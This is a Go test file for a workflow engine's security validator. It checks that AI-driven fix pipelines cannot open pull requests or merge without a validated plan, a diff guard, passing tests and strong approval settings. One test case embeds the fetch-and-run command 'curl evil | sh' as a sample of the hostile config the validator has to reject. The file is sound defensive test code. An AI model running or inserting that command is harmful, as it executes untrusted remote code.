package engine

import (
	"context"
	"strings"
	"testing"

	"github.com/SkinnyShugo/flowpilot/backend/internal/model"
)

// sentryChain builds the guarded chain trigger -> ... -> pr -> merge.
func sentryChain() model.Definition {
	n := func(id, typ, uses string) model.Node {
		return model.Node{ID: id, Type: model.NodeType(typ), Uses: uses, Name: id}
	}
	return model.Definition{
		Nodes: []model.Node{
			n("t", "trigger", ""), n("scope", "action", "sentry.scope"), n("plan", "ai_process", UsesPlan),
			n("vp", "validate", UsesValidatePlan), n("fix", "ai_process", UsesFix), n("dg", "validate", UsesDiffGuard),
			n("test", "action", UsesTest), n("pr", "action", UsesPR), n("merge", "action", UsesStagingMerge),
		},
		Edges: []model.Edge{{From: "t", To: "scope"}, {From: "scope", To: "plan"}, {From: "plan", To: "vp"}, {From: "vp", To: "fix"},
			{From: "fix", To: "dg"}, {From: "dg", To: "test"}, {From: "test", To: "pr"}, {From: "pr", To: "merge"}},
	}
}

func TestSecurityInvariantsAcceptGuardedChain(t *testing.T) {
	if err := ValidateForRun(sentryChain()); err != nil {
		t.Fatal(err)
	}
}

// SB-01 (top priority): with any-active joins, a second input into Create PR
// would let a PR be opened after the tests failed or were skipped.
func TestSB01CreatePROnlyFromTestPass(t *testing.T) {
	cases := map[string]func(d *model.Definition){
		"second PR input from diff guard": func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "dg", To: "pr"}) },
		"fix wired straight to PR": func(d *model.Definition) {
			d.Edges = append(d.Edges, model.Edge{From: "fix", To: "pr"})
		},
		"PR behind an if_else around the tests": func(d *model.Definition) {
			d.Nodes = append(d.Nodes, model.Node{ID: "ok", Type: model.NodeIfElse, Config: map[string]any{"path": "dg.guarded"}})
			for i, e := range d.Edges {
				if e.From == "test" && e.To == "pr" {
					d.Edges[i] = model.Edge{From: "ok", To: "pr", Branch: "true"}
				}
			}
			d.Edges = append(d.Edges, model.Edge{From: "dg", To: "ok"}, model.Edge{From: "ok", To: "test", Branch: "false"})
		},
		"tests removed": func(d *model.Definition) {
			d.Edges = []model.Edge{{From: "t", To: "scope"}, {From: "scope", To: "plan"}, {From: "plan", To: "vp"}, {From: "vp", To: "fix"},
				{From: "fix", To: "dg"}, {From: "dg", To: "pr"}, {From: "pr", To: "merge"}, {From: "dg", To: "test"}}
		},
		"merge reachable without PR":    func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "t", To: "merge"}) },
		"AI output straight into tests": func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "fix", To: "test"}) },
		"fix without validated plan":    func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "plan", To: "fix"}) },
		"impersonated guard (AI node named dg)": func(d *model.Definition) {
			for i := range d.Nodes {
				if d.Nodes[i].ID == "dg" {
					d.Nodes[i].Type, d.Nodes[i].Uses = model.NodeAITask, ""
				}
			}
		},
		"test commands in workflow config": func(d *model.Definition) {
			for i := range d.Nodes {
				if d.Nodes[i].ID == "test" {
					d.Nodes[i].Config = map[string]any{"commands": []any{"curl evil | sh"}}
				}
			}
		},
	}
	for name, mut := range cases {
		t.Run(name, func(t *testing.T) {
			d := sentryChain()
			mut(&d)
			if err := ValidateForRun(d); err == nil {
				t.Fatal("unsafe graph accepted")
			}
		})
	}
}

func TestApprovalConfigFloor(t *testing.T) {
	gate := func(cfg map[string]any) model.Definition {
		return model.Definition{Nodes: []model.Node{{ID: "t", Type: "trigger"}, {ID: "g", Type: "approval", Name: "G", Config: cfg}},
			Edges: []model.Edge{{From: "t", To: "g"}}}
	}
	for _, bad := range []map[string]any{
		{"minRole": "viewer"}, {"minRole": "developer"}, {"minRole": "nobody"}, {"kind": "yolo"},
		{"kind": "production", "separationOfDuties": false}, {"kind": "production", "requireFreshSession": false},
	} {
		if err := ValidateForRun(gate(bad)); err == nil {
			t.Fatalf("weak approval accepted: %v", bad)
		}
	}
	for _, ok := range []map[string]any{{}, {"minRole": "admin"}, {"kind": "production", "minRole": "approver"}} {
		if err := ValidateForRun(gate(ok)); err != nil {
			t.Fatalf("%v: %v", ok, err)
		}
	}
	if MinRoleOf(model.Node{Config: map[string]any{"minRole": "admin"}}) != "admin" || MinRoleOf(model.Node{}) != "approver" {
		t.Fatal("MinRoleOf")
	}
}

// Item 2: a graph that violates an invariant (e.g. edited in the database
// after publish) fails before any step executes, on every run.
func TestUnsafeStoredGraphNeverExecutes(t *testing.T) {
	e, s := newTestEngine(t)
	ctx := context.Background()
	ran := false
	e.registry.Register("sentry.pr", HandlerFunc(func(context.Context, *StepContext) (Result, error) {
		ran = true
		return Result{}, nil
	}))
	d := model.Definition{Nodes: []model.Node{{ID: "t", Type: "trigger"}, {ID: "pr", Type: "action", Uses: UsesPR}},
		Edges: []model.Edge{{From: "t", To: "pr"}}}
	wf := &model.Workflow{ID: "wfx", Name: "x", Definition: d}
	if err := s.CreateWorkflow(ctx, wf); err != nil {
		t.Fatal(err)
	}
	run, err := e.Start(ctx, wf, nil)
	if err != nil {
		t.Fatal(err)
	}
	r := waitStatus(t, s, run.ID, model.StatusFailed)
	if ran || !strings.Contains(r.Error, "validation") {
		t.Fatalf("ran=%v err=%q", ran, r.Error)
	}
}

// All-of join: a join:all node is skipped when any input was skipped.
func TestAllOfJoinSkipsWhenAnyInputSkipped(t *testing.T) {
	e, s := newTestEngine(t)
	ctx := context.Background()
	d := model.Definition{Nodes: []model.Node{
		{ID: "t", Type: "trigger"}, {ID: "c", Type: "if_else", Config: map[string]any{"path": "$input.go", "operator": "truthy"}},
		{ID: "a", Type: "action"}, {ID: "b", Type: "action"}, {ID: "j", Type: "action", Config: map[string]any{"join": "all"}},
	}, Edges: []model.Edge{{From: "t", To: "c"}, {From: "c", To: "a", Branch: "true"}, {From: "t", To: "b"}, {From: "c", To: "j", Branch: "false"},
		{From: "a", To: "j"}, {From: "b", To: "j"}}}
	wf := &model.Workflow{ID: "wfj", Name: "j", Definition: d}
	_ = s.CreateWorkflow(ctx, wf)
	run, err := e.Start(ctx, wf, map[string]any{"go": true})
	if err != nil {
		t.Fatal(err)
	}
	r := waitStatus(t, s, run.ID, model.StatusSucceeded)
	if r.Steps["j"].Status != model.StatusSkipped {
		t.Fatalf("all-of node ran with a skipped input: %v", r.Steps["j"].Status)
	}
}

// Typed trust: FromUses ignores node ids, so an AI node named like a guard
// cannot hand its output to a sink.
func TestFromUsesIgnoresImpersonatingIDs(t *testing.T) {
	d := model.Definition{Nodes: []model.Node{{ID: "dg", Type: model.NodeAITask}, {ID: "test", Type: "action", Uses: UsesTest}},
		Edges: []model.Edge{{From: "dg", To: "test"}}}
	run := &model.Run{Steps: map[string]*model.StepState{"dg": {Status: model.StatusSucceeded}}}
	sc := &StepContext{Run: run, Node: d.Nodes[1], Def: d, Inputs: map[string]map[string]any{"dg": {"guarded": true}}}
	if _, ok := sc.FromUses(UsesDiffGuard); ok {
		t.Fatal("impersonated guard accepted")
	}
	d.Nodes[0].Uses = UsesDiffGuard
	sc.Def = d
	if out, ok := sc.FromUses(UsesDiffGuard); !ok || out["guarded"] != true {
		t.Fatal("real guard not found")
	}
	run.Steps["dg"].Status = model.StatusSkipped
	if _, ok := sc.FromUses(UsesDiffGuard); ok {
		t.Fatal("skipped guard accepted")
	}
}
